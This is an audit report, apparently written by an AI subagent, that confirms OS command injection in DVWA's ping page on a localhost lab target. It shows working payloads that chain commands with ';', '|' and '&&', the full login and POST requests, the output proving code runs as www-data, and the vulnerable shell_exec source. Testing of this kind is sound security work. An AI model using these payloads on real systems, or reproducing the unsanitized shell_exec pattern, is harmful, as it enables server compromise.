# H2 Audit — Independent Command Injection Re-test

**Hypothesis:** H2  
**Class:** command-injection  
**Location:** `vulnerabilities/exec/`  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Target:** `http://localhost:4280`  
**Auth:** admin / password, security level **low**  
**Date:** 2026-08-03  

## Claim under audit

The ping utility at `vulnerabilities/exec/` passes the `ip` parameter directly into `shell_exec` without sanitization, enabling OS command injection via shell metacharacters.

## Independent test design

- **Own payloads** (not taken from any prior evidence file):
  1. `127.0.0.1; id; echo AUDIT_H2_MARKER_9f3c` — semicolon chaining + unique auditor marker
  2. `127.0.0.1 | uname -a` — pipe
  3. `127.0.0.1 && whoami` — AND chaining
- **Success criterion:** Response `<pre>` body contains output from the injected OS commands (not just ping), and specifically the unique marker `AUDIT_H2_MARKER_9f3c` for payload 1.

## Setup

1. `GET /login.php` → extract CSRF `user_token`
2. `POST /login.php` with `username=admin&password=password&Login=Login&user_token=...`
3. Confirmed session: security level already **low**, user **admin**
4. Form at `/vulnerabilities/exec/`: `POST`, field `ip`, submit name `Submit`

## Results

### Baseline (benign)

```
POST /vulnerabilities/exec/
ip=127.0.0.1&Submit=Submit
```

Response `<pre>` contained only normal `ping` statistics for 127.0.0.1 (4 packets). No shell identity output.

### Payload 1 — semicolon injection (primary)

```
POST /vulnerabilities/exec/
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1%3B+id%3B+echo+AUDIT_H2_MARKER_9f3c&Submit=Submit
```

Observed in response `<pre>` (after normal ping output):

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
AUDIT_H2_MARKER_9f3c
```

**Success criterion met:** `id` ran as the web user and the unique auditor marker was echoed.

### Payload 2 — pipe

```
ip=127.0.0.1 | uname -a
```

Response `<pre>`:

```
Linux 7e74ff468b27 6.12.76-linuxkit #1 SMP Tue Jul 21 14:38:37 UTC 2026 x86_64 GNU/Linux
```

(Pipe replaced ping stdout with `uname` output.)

### Payload 3 — AND chaining

```
ip=127.0.0.1 && whoami
```

Response `<pre>` included normal ping output followed by:

```
www-data
```

## Independent source corroboration

Read-only clone `targets/dvwa/vulnerabilities/exec/source/low.php` (not verifier notes):

```php
$target = $_REQUEST[ 'ip' ];
// ...
$cmd = shell_exec( 'ping  -c 4 ' . $target );
$html .= "<pre>{$cmd}</pre>";
```

User-controlled `ip` is concatenated into the shell command string with no escaping or allowlist. Matches live behavior.

## Verdict

**audited-confirmed**

Command injection is real and independently reproducible: shell metacharacters in `ip` cause the server (as `www-data`) to execute arbitrary commands via `shell_exec` on the low security level of DVWA’s Command Injection page.
